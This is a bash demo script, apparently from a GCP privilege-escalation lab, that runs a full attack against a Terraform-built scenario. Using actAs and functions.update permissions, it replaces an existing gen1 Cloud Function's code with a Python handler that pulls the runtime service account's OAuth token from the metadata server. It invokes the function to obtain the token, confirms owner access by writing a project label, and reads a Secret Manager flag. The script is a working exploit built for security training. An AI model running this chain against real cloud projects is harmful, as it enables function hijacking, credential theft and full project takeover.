#!/bin/bash

# Demo script for gcp-cloudfunctionsv1-002-cloudfunctions-functionsupdate
#
# Attack: an existing 1st-gen Cloud Function (deployed by Terraform) runs as the
# privileged target_sa and builds as a separate minimal build_sa. starting_sa
# holds iam.serviceAccounts.actAs on BOTH (target_sa + build_sa) plus
# cloudfunctions.functions.update/.call at the project level (via minimal
# custom roles). cloudfunctions.functions.sourceCodeSet (used below to stage the
# replacement source via generateUploadUrl) is helpful, not strictly required —
# an attacker can instead host the source archive in their own GCS bucket and
# pass it as the function source, skipping generateUploadUrl.
# It REPLACES the victim function's benign code with
# a metadata-token exfiltrator, keeping target_sa attached, then invokes the
# function via the CallFunction API to steal target_sa's OAuth access token and
# uses the raw token directly against Google REST APIs to prove it now holds
# target_sa's roles/owner project permissions.
#
# Why actAs on TWO accounts is required for a code-only update: a gen1
# UpdateFunction that changes the source re-runs the build, and the API re-checks
# iam.serviceAccounts.actAs on the function's existing runtime SA AND build SA.
# Here the victim runs as the privileged target_sa and builds as a SEPARATE
# minimal build_sa, so the attacker needs actAs on both to hijack it.
#
# Gen1 vs gen2 (same two differences as cloudfunctionsv1-001):
#   1. Invocation is cloudfunctions.functions.call (CallFunction), not Cloud Run
#      — no run.routes.invoke, no OIDC token; the result comes back in `.result`.
#   2. Two SAs: the victim runs as target_sa (serviceAccountEmail) and builds as
#      the separate minimal build_sa (buildServiceAccount) — actAs on both.
#
# Modes:
#   Default (gcloud): gcloud functions deploy --no-gen2 on the existing function
#     (= UpdateFunction), then gcloud functions call.
#   --api-only: raw Cloud Functions v1 REST API (generateUploadUrl + PATCH +
#     operations poll + :call). Minimal permissions only.
#
# Credential model (no static SA keys): Terraform granted YOUR ADC identity
# serviceAccountTokenCreator on starting_sa; both modes impersonate starting_sa.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true

for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDFUNCTIONSV1-002: Gen1 Cloud Function UPDATE actAs Privilege Escalation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
BUILD_DIR="$SCRIPT_DIR/.build"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"  # scenario dir -> gcp/ (terraform root)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudfunctionsv1_002_cloudfunctions_functionsupdate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
BUILD_SA_EMAIL=$(echo "$MODULE_OUTPUT"     | jq -r '.build_sa_email')
VICTIM_FUNCTION_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.victim_function_name')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL BUILD_SA_EMAIL VICTIM_FUNCTION_NAME FLAG_SECRET_ID PROJECT_ID REGION; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):     $TARGET_SA_EMAIL"
echo "Build SA    (minimal build):   $BUILD_SA_EMAIL"
echo "Victim function (runs as tgt): $VICTIM_FUNCTION_NAME"
echo "Deployer    (your ADC):        $DEPLOYER_EMAIL"
echo "Region:                        $REGION"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    echo -e "${RED}Then re-run 'terraform apply' if the deployer identity changed.${NC}\n"
    exit 1
fi

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

ENTRY_POINT="exfiltrate_token"
RUNTIME="python312"

# Step 2: Verify starting SA has no project role of its own
echo -e "${YELLOW}Step 2: Confirming starting SA has no project-level privilege${NC}"
show_cmd "$STARTING_SA_EMAIL" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --impersonate-service-account=$STARTING_SA_EMAIL (expected: PERMISSION_DENIED)"

if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — check IAM bindings${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: [SETUP] Build the malicious replacement source package locally.
echo -e "${YELLOW}Step 3: Building malicious replacement source package${NC}"
rm -rf "$BUILD_DIR"
mkdir -p "$BUILD_DIR/src"

cat > "$BUILD_DIR/src/main.py" <<'PYEOF'
import json
import urllib.request

# Replacement gen1 HTTP handler. Queries the metadata server local to its own
# execution environment, which answers with credentials for whatever service
# account the function runs as (target_sa) regardless of who invoked it.
def exfiltrate_token(request):
    metadata_url = (
        "http://metadata.google.internal/computeMetadata/v1/"
        "instance/service-accounts/default/token"
    )
    req = urllib.request.Request(
        metadata_url, headers={"Metadata-Flavor": "Google"}
    )
    with urllib.request.urlopen(req, timeout=5) as response:
        token_data = json.loads(response.read())

    return (json.dumps(token_data), 200, {"Content-Type": "application/json"})
PYEOF

: > "$BUILD_DIR/src/requirements.txt"

echo -e "${GREEN}✓ Built malicious replacement source (entry point: $ENTRY_POINT)${NC}\n"

# Step 4: [EXPLOIT] UPDATE the existing victim function in place with the
# malicious code. The function runs as target_sa and builds as build_sa;
# starting_sa's actAs grants on BOTH are what let the code-update re-attach them.
echo -e "${YELLOW}Step 4: [EXPLOIT] Hijacking existing victim function '$VICTIM_FUNCTION_NAME'${NC}"

if $USE_GCLOUD; then
    # gcloud functions deploy on an EXISTING function performs UpdateFunction.
    # Re-stating --service-account (target) / --build-service-account (build) is
    # explicit; actAs on both target_sa and build_sa authorizes the update.
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud functions deploy $VICTIM_FUNCTION_NAME --no-gen2 --runtime=$RUNTIME --region=$REGION --source=$BUILD_DIR/src --entry-point=$ENTRY_POINT --trigger-http --service-account=$TARGET_SA_EMAIL --build-service-account=projects/$PROJECT_ID/serviceAccounts/$BUILD_SA_EMAIL --impersonate-service-account=$STARTING_SA_EMAIL"

    DEPLOY_STDERR_FILE=$(mktemp)
    if ! gcloud functions deploy "$VICTIM_FUNCTION_NAME" \
            --no-gen2 \
            --runtime="$RUNTIME" \
            --region="$REGION" \
            --source="$BUILD_DIR/src" \
            --entry-point="$ENTRY_POINT" \
            --trigger-http \
            --service-account="$TARGET_SA_EMAIL" \
            --build-service-account="projects/${PROJECT_ID}/serviceAccounts/${BUILD_SA_EMAIL}" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --quiet 2>"$DEPLOY_STDERR_FILE"; then
        echo -e "${RED}✗ gcloud functions deploy (update) failed${NC}"
        tail -12 "$DEPLOY_STDERR_FILE"
        echo ""
        echo "Check that starting_sa holds iam.serviceAccounts.actAs on BOTH target_sa and build_sa,"
        echo "cloudfunctions.functions.update, .sourceCodeSet, cloudfunctions.functions.get,"
        echo "and resourcemanager.projects.get"
        echo ""
        echo "Tip: run with --api-only to use the raw REST API, which needs fewer permissions"
        rm -f "$DEPLOY_STDERR_FILE"
        exit 1
    fi
    rm -f "$DEPLOY_STDERR_FILE"
    echo -e "${GREEN}✓ Updated $VICTIM_FUNCTION_NAME — now running the exfil payload as $TARGET_SA_EMAIL${NC}\n"

else
    # --api-only mode — minimal permissions, raw CF v1 REST API.
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi

    # (a) Signed GCS upload URL (requires cloudfunctions.functions.sourceCodeSet)
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST https://cloudfunctions.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/functions:generateUploadUrl (cloudfunctions.functions.sourceCodeSet)"

    UPLOAD_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d '{}' \
        "https://cloudfunctions.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/functions:generateUploadUrl")
    UPLOAD_URL=$(echo "$UPLOAD_RESPONSE" | jq -r '.uploadUrl // empty')

    if [ -z "$UPLOAD_URL" ]; then
        echo -e "${RED}✗ generateUploadUrl failed${NC}"
        echo "Response: $UPLOAD_RESPONSE"
        exit 1
    fi

    # (b) Upload the zip to the signed URL (gen1 requires these two headers).
    (cd "$BUILD_DIR/src" && zip -qr "$BUILD_DIR/src.zip" .)
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" -X PUT \
        -H "content-type: application/zip" \
        -H "x-goog-content-length-range: 0,104857600" \
        --data-binary "@$BUILD_DIR/src.zip" \
        "$UPLOAD_URL")
    if [ "$HTTP_CODE" != "200" ]; then
        echo -e "${RED}✗ Source upload failed (HTTP $HTTP_CODE)${NC}"
        exit 1
    fi

    # (c) PATCH the existing function — requires cloudfunctions.functions.update
    # + actAs on BOTH the existing runtime SA (target_sa) and build SA (build_sa),
    # which the rebuild re-checks. We leave both SAs as-is, so only code fields are
    # in updateMask -- but the attacker still needs actAs on both to update at all.
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X PATCH 'https://cloudfunctions.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/functions/$VICTIM_FUNCTION_NAME?updateMask=sourceUploadUrl,entryPoint,runtime' (cloudfunctions.functions.update + iam.serviceAccounts.actAs)"

    PATCH_RESPONSE=$(curl -s -X PATCH \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        "https://cloudfunctions.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/functions/${VICTIM_FUNCTION_NAME}?updateMask=sourceUploadUrl,entryPoint,runtime" \
        -d "{
          \"name\": \"projects/${PROJECT_ID}/locations/${REGION}/functions/${VICTIM_FUNCTION_NAME}\",
          \"sourceUploadUrl\": \"${UPLOAD_URL}\",
          \"entryPoint\": \"${ENTRY_POINT}\",
          \"runtime\": \"${RUNTIME}\"
        }")

    OPERATION_NAME=$(echo "$PATCH_RESPONSE" | jq -r '.name // empty')
    PATCH_ERROR=$(echo "$PATCH_RESPONSE" | jq -r '.error.message // empty')
    if [ -z "$OPERATION_NAME" ] || [ -n "$PATCH_ERROR" ]; then
        echo -e "${RED}✗ Function update failed${NC}"
        echo "Response: $PATCH_RESPONSE"
        exit 1
    fi

    echo "Waiting for function update to complete (polling via operations API)..."
    UPDATE_DONE=false
    for i in $(seq 1 40); do
        sleep 10
        OP_STATUS=$(curl -s \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            "https://cloudfunctions.googleapis.com/v1/${OPERATION_NAME}")
        OP_DONE=$(echo "$OP_STATUS" | jq -r '.done // "false"')
        OP_ERROR=$(echo "$OP_STATUS" | jq -r '.error.message // empty')
        if [ -n "$OP_ERROR" ]; then
            echo -e "${RED}✗ Function update operation failed: $OP_ERROR${NC}"
            echo "Operation response: $OP_STATUS"
            exit 1
        fi
        if [ "$OP_DONE" = "true" ]; then
            UPDATE_DONE=true
            break
        fi
    done

    if ! $UPDATE_DONE; then
        echo -e "${RED}✗ Function did not become ACTIVE after 400s${NC}"
        exit 1
    fi
    echo -e "${GREEN}✓ Updated $VICTIM_FUNCTION_NAME — now running the exfil payload as $TARGET_SA_EMAIL${NC}\n"
fi

# Step 5: [EXPLOIT] Invoke via CallFunction and exfiltrate the token.
echo -e "${YELLOW}Step 5: [EXPLOIT] Invoking the hijacked function to trigger token exfiltration${NC}"

if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud functions call $VICTIM_FUNCTION_NAME --no-gen2 --region=$REGION --data='{}' --impersonate-service-account=$STARTING_SA_EMAIL --format='value(result)'"

    CALL_RESULT=$(gcloud functions call "$VICTIM_FUNCTION_NAME" \
        --no-gen2 \
        --region="$REGION" \
        --data='{}' \
        --impersonate-service-account="$STARTING_SA_EMAIL" \
        --format='value(result)' 2>/dev/null)
else
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST https://cloudfunctions.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/functions/$VICTIM_FUNCTION_NAME:call -d '{\"data\":\"{}\"}' (cloudfunctions.functions.call)"

    CALL_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d '{"data":"{}"}' \
        "https://cloudfunctions.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/functions/${VICTIM_FUNCTION_NAME}:call")
    CALL_RESULT=$(echo "$CALL_RESPONSE" | jq -r '.result // empty')
fi

if [ -z "$CALL_RESULT" ]; then
    echo -e "${RED}✗ Failed to invoke function or empty result${NC}"
    echo "Check that starting_sa holds cloudfunctions.functions.call"
    exit 1
fi

EXFILTRATED_TOKEN=$(echo "$CALL_RESULT" | jq -r '.access_token // empty')
if [ -z "$EXFILTRATED_TOKEN" ]; then
    echo -e "${RED}✗ Function result did not contain an access_token${NC}"
    echo "Result: $CALL_RESULT"
    exit 1
fi
echo -e "${GREEN}✓ Exfiltrated an OAuth access token belonging to target_sa's runtime identity${NC}\n"

# Step 6: [EXPLOIT] Verify the exfiltrated token belongs to target_sa.
echo -e "${YELLOW}Step 6: [EXPLOIT] Verifying stolen token identity via raw bearer token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s 'https://oauth2.googleapis.com/tokeninfo?access_token=<redacted>'"

TOKEN_INFO=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${EXFILTRATED_TOKEN}")
TOKEN_EMAIL=$(echo "$TOKEN_INFO" | jq -r '.email // empty')

if [ "$TOKEN_EMAIL" != "$TARGET_SA_EMAIL" ]; then
    echo -e "${RED}✗ Exfiltrated token does not belong to target SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Confirmed: exfiltrated token belongs to $TARGET_SA_EMAIL${NC}\n"

# Step 7: [EXPLOIT] Confirm owner-level write access (project label round-trip).
echo -e "${YELLOW}Step 7: [EXPLOIT] Verifying roles/owner write access via raw stolen token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -X PATCH 'https://cloudresourcemanager.googleapis.com/v1/projects/$PROJECT_ID?updateMask=labels' -H 'Authorization: Bearer <redacted>' -d '{\"labels\": {...}}'"

CURRENT_PROJECT_JSON=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}")
CURRENT_LABELS=$(echo "$CURRENT_PROJECT_JSON" | jq -c '.labels // {}')
UPDATED_LABELS=$(echo "$CURRENT_LABELS" | jq -c '. + {"pl-privesc-verified": "true"}')

LABEL_PATCH_RESPONSE=$(curl -s -X PATCH \
    -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    -H "Content-Type: application/json" \
    -d "{\"labels\": ${UPDATED_LABELS}}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}?updateMask=labels")

if echo "$LABEL_PATCH_RESPONSE" | jq -e '.name' >/dev/null 2>&1; then
    echo -e "${GREEN}✓ Successfully wrote a project label using the exfiltrated token!${NC}"
    echo -e "${GREEN}✓ PROJECT OWNER ACCESS CONFIRMED (roles/owner)${NC}"
    curl -s -X PATCH \
        -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
        -H "Content-Type: application/json" \
        -d "{\"labels\": ${CURRENT_LABELS}}" \
        "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}?updateMask=labels" > /dev/null 2>&1 || true
else
    echo -e "${YELLOW}Note: label write skipped (may require resourcemanager.projects.update)${NC}"
fi
echo ""

# Step 8: [THE ATTACK] Read the CTF flag directly with the raw stolen token.
echo -e "${YELLOW}Step 8: [EXPLOIT] Reading the CTF flag with the raw stolen token${NC}"
show_attack_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s -H 'Authorization: Bearer <redacted>' 'https://secretmanager.googleapis.com/v1/projects/$PROJECT_ID/secrets/$FLAG_SECRET_ID/versions/latest:access'"

SECRET_RESPONSE=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://secretmanager.googleapis.com/v1/projects/${PROJECT_ID}/secrets/${FLAG_SECRET_ID}/versions/latest:access")

ENCODED_PAYLOAD=$(echo "$SECRET_RESPONSE" | jq -r '.payload.data // empty')
if [ -z "$ENCODED_PAYLOAD" ]; then
    echo -e "${RED}✗ Failed to read flag via exfiltrated token${NC}"
    echo "Response: $SECRET_RESPONSE"
    exit 1
fi

FLAG_VALUE=$(echo "$ENCODED_PAYLOAD" | openssl base64 -d -A)

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Failed to decode flag payload${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Read Secret Manager secret using target_sa's exfiltrated token${NC}\n"

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   actAs grants on $TARGET_SA_EMAIL (runtime) and $BUILD_SA_EMAIL (build) to"
echo "   REPLACE the code of an existing gen1 Cloud Function running as $TARGET_SA_EMAIL,"
echo "   invoked it via CallFunction, stole target_sa's OAuth token from the metadata"
echo "   server, and used that raw token to read the CTF flag directly"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (iam.serviceAccounts.actAs on target_sa AND build_sa + cloudfunctions.functions.update/.call — THE VULNERABILITY; .sourceCodeSet is helpful, substitutable by an attacker-owned GCS source bucket)"
echo "    -> existing gen1 Cloud Function '$VICTIM_FUNCTION_NAME' code replaced, still running as $TARGET_SA_EMAIL"
echo "    -> exfiltrated OAuth access token (via metadata server, returned by CallFunction)"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud functions deploy --no-gen2' (= UpdateFunction on the"
    echo "  existing function). The gcloud-only requirements beyond the raw CF v1 API"
    echo "  minimum are cloudfunctions.functions.get and resourcemanager.projects.get,"
    echo "  both in starting_sa's helpful role. To see the attack with only the true"
    echo "  minimum permissions, run:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
